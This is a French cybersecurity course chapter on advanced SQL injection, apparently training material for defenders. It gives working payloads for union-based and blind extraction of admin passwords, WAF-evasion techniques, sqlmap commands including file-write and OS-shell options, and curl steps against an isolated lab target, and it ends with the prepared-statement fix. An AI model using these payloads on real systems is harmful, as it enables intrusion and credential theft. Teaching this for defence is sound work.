---
title: Injection SQL en profondeur — au-delà des bases
chapter: 6
course: fichiers-bdd
difficulty: advanced
duration: 70
tags: [injection-sql, sqlmap, blind-sqli, second-order, waf, out-of-band, evasion]
ceh_modules: ["Module 14 - Hacking Web Applications", "Module 15 - SQL Injection"]
objectives:
  - Replacer l'injection SQL dans le socle relationnel (chapitre 3) et le cours Sécurité Web (chapitre 3)
  - Mener une injection union-based de façon méthodique, du nombre de colonnes à l'exfiltration
  - Comprendre et conduire une injection en aveugle (boolean, time) et hors-bande (OOB)
  - Reconnaître l'injection second-order et les points d'injection non évidents
  - Comprendre l'évasion de filtres et de WAF, et pourquoi elle ne tient jamais face aux requêtes préparées
  - Utiliser sqlmap de façon raisonnée dans le cadre strict d'un lab autorisé
---

## Introduction

L'injection SQL a déjà été rencontrée deux fois. Le cours **Sécurité Web (chapitre 3)** l'a présentée du point de vue du défenseur et du développeur : comment la faille naît dans le code, comment la reconnaître à la lecture et la corriger par des requêtes préparées. Le **chapitre 3 de ce cours** a posé le socle relationnel indispensable : `WHERE`, `JOIN`, `UNION`, le catalogue `information_schema`, et pourquoi `admin' --` contourne une authentification.

Ce chapitre réunit les deux et va plus loin, côté offensif, pour **comprendre finement ce que l'on défend**. On y traite les techniques que le défenseur doit connaître pour mesurer un risque et prioriser une correction : l'injection union-based menée pas à pas, l'injection en aveugle sous ses deux formes, l'injection hors-bande, l'injection différée (second-order), l'évasion de filtres et de WAF, et l'automatisation avec sqlmap. Tout cela reste encadré par une règle non négociable : ces techniques ne s'exercent que dans un **lab autorisé**, comme le lab `web-001` fourni par Nyx.

<LegalCallout>
Tester une injection SQL sur un système sans autorisation écrite est une infraction pénale (en France, articles 323-1 et suivants du Code pénal ; cours Droit et Réglementation, chapitre 2). Tout ce qui suit se pratique uniquement sur les environnements de lab prévus à cet effet, isolés dans un réseau Docker dédié à ta session. L'objectif est défensif : comprendre l'attaque pour la détecter, la corriger et en mesurer l'impact.
</LegalCallout>

À la fin de ce chapitre, tu sauras dérouler une injection union-based complète, extraire une information en aveugle, reconnaître une injection second-order et des points d'injection inattendus, décrire les grandes familles d'évasion de WAF, et expliquer pourquoi la requête préparée rend toutes ces techniques sans objet.

## Rappel et cartographie des types d'injection

Le cours Sécurité Web a introduit les quatre grandes familles. On les complète ici avec deux variantes avancées, et surtout avec la **méthode** qui mène de la détection à l'exfiltration.

<CompareTable
  titleA="Type (rappel Sécurité Web, ch.3)"
  titleB="Principe et usage"
  rows={[
    { a: "Union-based", b: "Combine, via UNION SELECT, le résultat d'une requête arbitraire à la requête légitime, affiché directement : la plus rapide quand les données sont visibles" },
    { a: "Error-based", b: "Force la base à révéler des données dans le texte d'un message d'erreur (ex. : EXTRACTVALUE sous MySQL, CAST sous PostgreSQL)" },
    { a: "Boolean-blind", b: "Aucune donnée affichée, mais le comportement de la page diffère selon qu'une condition injectée est vraie ou fausse" },
    { a: "Time-blind", b: "Aucune différence visible, mais une fonction de délai (SLEEP, pg_sleep) fait varier le temps de réponse selon la condition" },
    { a: "Out-of-band (OOB)", b: "La base déclenche une requête DNS ou HTTP vers un serveur contrôlé par l'attaquant : utile quand la réponse HTTP ne porte aucun signal" },
    { a: "Second-order (différée)", b: "L'entrée malveillante est d'abord stockée sans effet, puis interprétée plus tard par une autre requête, loin du point de saisie" },
  ]}
/>

Le choix de la technique n'est pas une préférence : il découle de ce que l'application **laisse filtrer**. Si les données s'affichent, union-based. Si seul un message d'erreur sort, error-based. Si la page change sans rien afficher, boolean-blind. Si rien ne change du tout, time-blind, puis out-of-band si même le temps n'est pas exploitable. Comprendre cette logique d'adaptation est l'essentiel : elle explique pourquoi « aucun symptôme visible » ne veut jamais dire « aucune faille ».

## Reconnaître le moteur de base de données

Avant d'exploiter, un attaquant identifie le SGBDR cible, car la syntaxe diffère. Le défenseur doit connaître ces différences pour lire des journaux et comprendre une charge. Elles complètent le tableau du chapitre 3 sur les catalogues système.

<CompareTable
  titleA="Élément"
  titleB="Selon le moteur"
  rows={[
    { a: "Concaténation de chaînes", b: "PostgreSQL et Oracle : a || b — MySQL : CONCAT(a, b) — SQL Server : a + b" },
    { a: "Commentaire", b: "-- (avec espace) partout — # propre à MySQL et MariaDB — les paires /*…*/ pour l'intérieur d'une requête" },
    { a: "Version", b: "version() sous PostgreSQL et MySQL — @@version sous SQL Server — v$version sous Oracle" },
    { a: "Fonction de délai", b: "pg_sleep(5) sous PostgreSQL — SLEEP(5) sous MySQL — WAITFOR DELAY '0:0:5' sous SQL Server" },
    { a: "Limiter les lignes", b: "LIMIT n sous PostgreSQL et MySQL — TOP n sous SQL Server — FETCH FIRST n ROWS sous Oracle" },
    { a: "Catalogue des tables", b: "information_schema.tables (MySQL, PostgreSQL, SQL Server) — sqlite_master (SQLite) — all_tables (Oracle)" },
  ]}
/>

## L'injection union-based, pas à pas

L'injection union-based est la plus pédagogique, car elle rend visible chaque étape. Elle s'appuie directement sur la règle vue au chapitre 3 : un `UNION SELECT` doit renvoyer **le même nombre de colonnes**, de types compatibles, que la requête originale. La démarche tient en quatre temps.

```mermaid
flowchart LR
    A["1. Détecter : une apostrophe casse-t-elle la requête ?"] --> B["2. Compter les colonnes (ORDER BY ou UNION SELECT NULL)"]
    B --> C["3. Trouver une colonne affichée (type texte)"]
    C --> D["4. Exfiltrer via information_schema puis les tables"]
```

### Étape 1 — Détecter

On perturbe l'entrée pour voir si elle atteint la structure de la requête. Une apostrophe qui provoque une erreur, ou un couple vrai/faux qui change la réponse, confirme l'injection.

```sql
-- La requête de l'application : SELECT nom, prix FROM produits WHERE id = [ENTREE]
1'                 -- provoque une erreur de syntaxe : signal d'injection
1 AND 1=1          -- page normale
1 AND 1=2          -- page différente (ou vide) : la condition est bien interprétée
```

### Étape 2 — Compter les colonnes

Deux méthodes. `ORDER BY n` trie par la n-ième colonne et échoue dès que `n` dépasse le nombre de colonnes : on augmente jusqu'à l'erreur. Ou l'on injecte directement `UNION SELECT NULL, NULL, …` jusqu'à ce que la requête passe. `NULL` est utilisé car il est compatible avec tous les types.

```sql
1 ORDER BY 1        -- ok
1 ORDER BY 2        -- ok
1 ORDER BY 3        -- erreur : la requête a donc 2 colonnes
0 UNION SELECT NULL, NULL   -- passe sans erreur : confirmé, 2 colonnes
```

### Étape 3 — Repérer une colonne affichée

Toutes les colonnes de la requête ne sont pas forcément affichées à l'écran. On remplace les `NULL` par des marqueurs reconnaissables pour voir lesquels apparaissent, en veillant à mettre une chaîne dans une colonne de type texte.

```sql
0 UNION SELECT 'AAAA', 'BBBB'   -- on repère 'AAAA' ou 'BBBB' dans la page
```

### Étape 4 — Exfiltrer

La colonne affichée devient une fenêtre sur toute la base, en passant par le catalogue système (chapitre 3). On découvre d'abord la version et le nom de la base, puis les tables, puis les colonnes, puis on lit les données.

```sql
-- Empreinte du serveur (ici PostgreSQL)
0 UNION SELECT version(), current_database()

-- Lister les tables de l'application
0 UNION SELECT table_name, NULL FROM information_schema.tables WHERE table_schema = 'public'

-- Lister les colonnes de la table visée
0 UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name = 'utilisateurs'

-- Extraire les identifiants (concaténation propre à PostgreSQL avec ||)
0 UNION SELECT nom || ':' || motdepasse, NULL FROM utilisateurs
```

<CehCallout>
Pour le CEH v13 (module 15) et l'OSCP+, retiens la séquence : détecter, compter les colonnes, trouver une colonne affichée, interroger `information_schema`, exfiltrer. Le même raisonnement s'applique à tous les moteurs ; seule la syntaxe de concaténation, de commentaire et du catalogue change (voir le tableau plus haut).
</CehCallout>

## L'injection en aveugle en détail

Quand rien ne s'affiche et qu'aucune erreur ne sort, l'attaquant passe à l'**aveugle** : il pose à la base des questions à réponse binaire et lit la réponse dans un signal indirect. C'est lent mais redoutablement fiable.

### Boolean-blind

On injecte une condition et on observe si la page se comporte comme pour « vrai » ou pour « faux ». En variant la condition, on déduit l'information caractère par caractère. La fonction `SUBSTRING` (ou `substr`) extrait un caractère, que l'on compare, et `ASCII`/`unicode` permet une recherche dichotomique bien plus rapide qu'un test lettre à lettre.

```sql
-- Le mot de passe de admin commence-t-il par 'N' ?
1 AND SUBSTRING((SELECT motdepasse FROM utilisateurs WHERE nom='admin'),1,1) = 'N' -- 

-- Recherche dichotomique : le code ASCII du 1er caractère est-il supérieur à 77 ('M') ?
1 AND ASCII(SUBSTRING((SELECT motdepasse FROM utilisateurs WHERE nom='admin'),1,1)) > 77 -- 
```

Chaque requête ne renvoie qu'un bit d'information (vrai ou faux), mais la dichotomie trouve un caractère ASCII en sept requêtes au lieu d'une centaine. Extraire un mot de passe de douze caractères demande ainsi moins d'une centaine de requêtes : rapide pour une machine, invisible pour un œil humain, d'où l'importance de la détection automatisée.

### Time-blind

Si la page ne change **jamais**, quelle que soit la condition, on introduit un délai conditionnel : la base ne « dit » rien, mais elle met plus longtemps à répondre quand la condition est vraie.

```sql
-- PostgreSQL : attendre 3 secondes si la condition est vraie
1 AND (SELECT CASE WHEN (ASCII(SUBSTRING((SELECT motdepasse FROM utilisateurs WHERE nom='admin'),1,1)) > 77) THEN pg_sleep(3) ELSE pg_sleep(0) END) IS NOT NULL -- 

-- MySQL : IF(condition, SLEEP(3), 0)
1 AND IF(ASCII(SUBSTRING((SELECT motdepasse FROM utilisateurs WHERE nom='admin'),1,1)) > 77, SLEEP(3), 0) -- 
```

<TipCallout>
Rappel du TP sqlmap (cours Sécurité Web, chapitre 3) : cette déduction, fastidieuse à la main, est exactement ce que sqlmap automatise. Comprendre le mécanisme explique pourquoi une injection en aveugle, bien que plus lente, reste pleinement exploitable sans aucun message d'erreur ni aucune donnée affichée. Côté défense, une rafale de requêtes quasi identiques ou des requêtes anormalement lentes sont des signaux de détection (voir le chapitre 5, journalisation).
</TipCallout>

### Out-of-band (OOB)

Il reste un cas : la page ne change pas et le temps de réponse n'est pas mesurable de façon fiable (trop de bruit réseau). L'attaquant demande alors à la base de **sortir de la connexion HTTP** pour émettre un signal vers un serveur qu'il contrôle, typiquement une résolution DNS dont le sous-domaine porte la donnée exfiltrée. Sous SQL Server, `xp_dirtree` vers un chemin UNC déclenche une requête réseau ; sous Oracle, `UTL_HTTP` ou `UTL_INADDR`. Cette technique contourne les filtres qui n'observent que la réponse HTTP, mais suppose que le serveur de base puisse émettre du trafic sortant — ce qu'un pare-feu de sortie bien réglé interdit. Pour le défenseur, c'est un argument de plus en faveur du filtrage **sortant**, pas seulement entrant.

## L'injection second-order

L'injection **second-order**, ou différée, est la plus sournoise. L'entrée malveillante est d'abord **stockée** sans effet, puis réutilisée plus tard, telle quelle, dans une autre requête. La faille ne se déclenche pas là où la donnée est saisie, ce qui la rend difficile à repérer en test dynamique.

Exemple classique : un utilisateur s'inscrit avec le nom `admin' --`. À l'inscription, le nom est correctement paramétré, donc stocké sans dégât. Mais si une fonctionnalité ultérieure — par exemple « changer mon mot de passe » — reconstruit une requête en **concaténant** ce nom récupéré en base, la charge se réveille à ce moment-là. La leçon est fondamentale : une donnée issue de la base de données est aussi peu fiable qu'une donnée issue du client. Il faut paramétrer **toutes** les requêtes, y compris celles qui réutilisent des valeurs déjà stockées.

<WarningCallout>
Le point d'injection n'est pas toujours un champ de formulaire évident. Un en-tête HTTP (`User-Agent`, `Referer`, `X-Forwarded-For`), un cookie, un nom de fichier téléversé, une valeur réutilisée depuis la base : tout ce qui finit concaténé dans une requête est un point d'injection potentiel. C'est pourquoi un audit sérieux lit le code pour tracer le parcours des données, au lieu de se limiter à tester les champs visibles.
</WarningCallout>

## Évasion de filtres et de WAF

Beaucoup d'applications ajoutent un filtrage par **liste noire** (bloquer le mot `UNION`, l'apostrophe, `OR`) ou déploient un **WAF** (Web Application Firewall) qui inspecte les requêtes. Ces défenses ralentissent un attaquant, mais elles filtrent des **motifs** que l'on peut réécrire sans changer l'effet de la requête. En comprendre les contournements, c'est comprendre pourquoi elles ne sont qu'un complément, jamais la correction.

<Steps steps={[
  { title: "Variation de casse", description: "Un filtre qui cherche 'UNION' en majuscules est contourné par 'UniOn' si la comparaison n'est pas insensible à la casse. Le moteur SQL, lui, ignore la casse des mots-clés." },
  { title: "Commentaires insérés", description: "Placer un commentaire au milieu d'un mot-clé, comme 'UN/**/ION SELECT', brise une correspondance de motif exacte sans gêner le moteur, qui ignore le commentaire." },
  { title: "Encodage alternatif", description: "Représenter les caractères filtrés en hexadécimal, en URL-encoding (parfois double), ou via CHAR()/CHR() : le filtre voit autre chose que ce que la base décodera." },
  { title: "Espaces de substitution", description: "Remplacer l'espace par un commentaire /**/, une tabulation, un saut de ligne ou une parenthèse, pour déjouer un filtre qui segmente sur les espaces." },
  { title: "Mots-clés équivalents", description: "Contourner un mot bloqué par un équivalent logique : remplacer OR par || sous MySQL, ou reconstruire une condition autrement." },
]} />

Ces techniques correspondent aux scripts de réécriture (`--tamper`) de sqlmap, comme `space2comment`, `randomcase` ou `charencode`. Un WAF à base de signatures bloque les charges les plus grossières, mais une charge réécrite passe souvent. C'est pourquoi un WAF ne doit **jamais** figurer comme correction d'une injection dans un rapport (rappel du cours Sécurité Web, chapitre 3) : il réduit le bruit et l'exposition aux outils automatisés, rien de plus.

<WarningCallout>
Ces techniques d'évasion illustrent pourquoi un filtrage par liste noire est fondamentalement fragile. La seule défense réellement fiable reste la **requête préparée** (prepared statement), qui sépare structurellement le code SQL des données : la saisie n'étant jamais interprétée comme du SQL, la variation de casse, les commentaires insérés et l'encodage deviennent sans objet. Le moindre privilège (chapitre 5) limite ensuite l'impact si une requête échappe malgré tout à la règle.
</WarningCallout>

## Automatiser avec sqlmap, de façon raisonnée

sqlmap automatise la détection et l'exploitation de toute la chaîne précédente. C'est un outil puissant, à n'employer que sur une cible autorisée. Quelques options structurantes, à comprendre plutôt qu'à copier :

- `-u "URL"` désigne la cible ; `--data` fournit un corps POST ; `--cookie` une session authentifiée.
- `--technique=BT` restreint aux techniques Boolean et Time (B, E, U, S, T, Q) ; `--level` et `--risk` élargissent les points et charges testés.
- `--dbms=postgresql` fixe le moteur pour gagner du temps ; `--banner` récupère sa version.
- `--dbs`, puis `--tables -D base`, puis `--columns -T table`, puis `--dump` suivent exactement la logique d'énumération manuelle.
- `--batch` répond par défaut à toutes les questions ; `--tamper=space2comment` applique une réécriture d'évasion.

<CehCallout>
Un compte de base de données aux privilèges excessifs transforme sqlmap en bien plus qu'un outil d'extraction : avec le privilège `FILE` sous MySQL, `--file-read` et `--file-write` lisent et écrivent des fichiers, et `--os-shell` peut tenter une exécution de commandes. Chaque capacité justifie une défense du chapitre 5 : requêtes préparées (l'outil n'a plus de point d'entrée), moindre privilège (pas de `FILE`, pas de superutilisateur), et désactivation des fonctions dangereuses (`COPY ... PROGRAM`, `xp_cmdshell`).
</CehCallout>

## Erreurs fréquentes

La première erreur, côté défenseur, est de conclure à l'absence d'injection faute de message d'erreur ou de donnée visible : l'aveugle et l'out-of-band existent précisément pour ces cas. La deuxième est d'oublier les points d'injection non évidents (en-têtes, cookies, valeurs relues en base) et de ne tester que les champs de formulaire. La troisième est de croire qu'un WAF ou un filtrage par liste noire corrige la faille, alors qu'ils se contournent par réécriture. La quatrième, côté apprenant, est de confondre union-based et aveugle : la première affiche les données, la seconde les déduit. La cinquième est de négliger l'injection second-order en paramétrant les requêtes d'entrée mais pas celles qui réutilisent des valeurs stockées.

## Lab — Mise en pratique

**Environnement** : Kali Linux (terminal Nyx Shell), lab `web-001` (« La Boutique Piratée »), isolé dans un réseau Docker dédié à ta session. La cible est `shop.lab` (10.10.0.10). Toute action reste confinée à ce lab autorisé.

<Steps steps={[
  { title: "Confirmer l'injection", description: "Ajoute une apostrophe au paramètre id du formulaire de recherche, puis compare un test vrai et un test faux. Une erreur, ou une page qui change, confirme que l'entrée atteint la structure de la requête.", code: "curl -s \"http://10.10.0.10/produit.php?id=1'\"\ncurl -s --data-urlencode \"id=1 AND 1=1\" -G http://10.10.0.10/produit.php\ncurl -s --data-urlencode \"id=1 AND 1=2\" -G http://10.10.0.10/produit.php" },
  { title: "Compter les colonnes", description: "Augmente le numéro de ORDER BY jusqu'à l'erreur : le dernier numéro qui fonctionne donne le nombre de colonnes. Confirme ensuite avec UNION SELECT NULL.", code: "curl -s --data-urlencode \"id=1 ORDER BY 3\" -G http://10.10.0.10/produit.php\ncurl -s --data-urlencode \"id=0 UNION SELECT NULL,NULL\" -G http://10.10.0.10/produit.php" },
  { title: "Identifier le moteur et exfiltrer", description: "Place un marqueur dans la colonne affichée, puis interroge le catalogue pour lister les tables et extraire les identifiants administrateur, en suivant la méthode union-based.", code: "curl -s --data-urlencode \"id=0 UNION SELECT version(),NULL\" -G http://10.10.0.10/produit.php\ncurl -s --data-urlencode \"id=0 UNION SELECT table_name,NULL FROM information_schema.tables WHERE table_schema='public'\" -G http://10.10.0.10/produit.php" },
  { title: "Observer une injection en aveugle", description: "Pose une question binaire sur le premier caractère d'un secret et observe que la page se comporte différemment selon que la condition est vraie ou fausse, sans jamais afficher le secret.", code: "curl -s --data-urlencode \"id=1 AND ASCII(SUBSTRING((SELECT motdepasse FROM utilisateurs WHERE nom='admin'),1,1))>77\" -G http://10.10.0.10/produit.php" },
  { title: "Automatiser avec sqlmap", description: "Lance sqlmap sur le même paramètre en restreignant aux techniques boolean et time, puis laisse-le identifier le moteur et énumérer les bases. N'emploie sqlmap que sur cette cible de lab autorisée.", code: "sqlmap -u \"http://10.10.0.10/produit.php?id=1\" --batch --technique=BT --banner --dbs" },
  { title: "Corriger et vérifier", description: "Réécris la requête vulnérable en requête préparée avec paramètre lié, puis rejoue les charges des étapes 1 à 4 : elles sont désormais traitées comme un simple identifiant et ne renvoient plus rien d'anormal. Explique pourquoi l'évasion de filtres devient sans objet." },
]} />

## À retenir

- Le type d'injection exploitable découle de ce que l'application laisse filtrer : données (union), erreur (error-based), comportement (boolean), délai (time), signal réseau (out-of-band).
- L'injection union-based suit quatre étapes : détecter, compter les colonnes, repérer une colonne affichée, exfiltrer via `information_schema`.
- L'injection en aveugle déduit l'information bit par bit via un signal indirect (comportement ou délai) ; la recherche dichotomique la rend rapide pour une machine.
- L'injection second-order se déclenche loin du point de saisie : toute donnée, même relue depuis la base, doit être paramétrée.
- Les points d'injection incluent en-têtes, cookies et noms de fichiers, pas seulement les champs de formulaire.
- L'évasion de filtres (casse, commentaires, encodage) montre qu'une liste noire ou un WAF se contourne ; seules les requêtes préparées corrigent la cause.
- sqlmap automatise toute la chaîne ; le moindre privilège et la désactivation des fonctions dangereuses bornent son impact.

## Questions de révision

1. Comment choisit-on entre une injection union-based, boolean-blind et time-blind, selon ce que révèle l'application ?
2. Décris les quatre étapes d'une injection union-based, de la détection à l'exfiltration.
3. Pourquoi la recherche dichotomique accélère-t-elle considérablement une injection boolean-blind ?
4. Dans quel cas une injection out-of-band est-elle utile, et quelle condition réseau faut-il pour qu'elle réussisse ?
5. Qu'est-ce qui rend une injection second-order plus difficile à repérer qu'une injection directe ?
6. Cite trois techniques d'évasion d'un filtre par liste noire et explique pourquoi chacune trompe le filtre mais pas le moteur SQL.
7. Pourquoi les requêtes préparées rendent-elles sans objet l'ensemble des techniques d'évasion présentées ?
8. En quoi un compte de base de données aux privilèges excessifs aggrave-t-il l'impact d'une injection exploitée par sqlmap ?
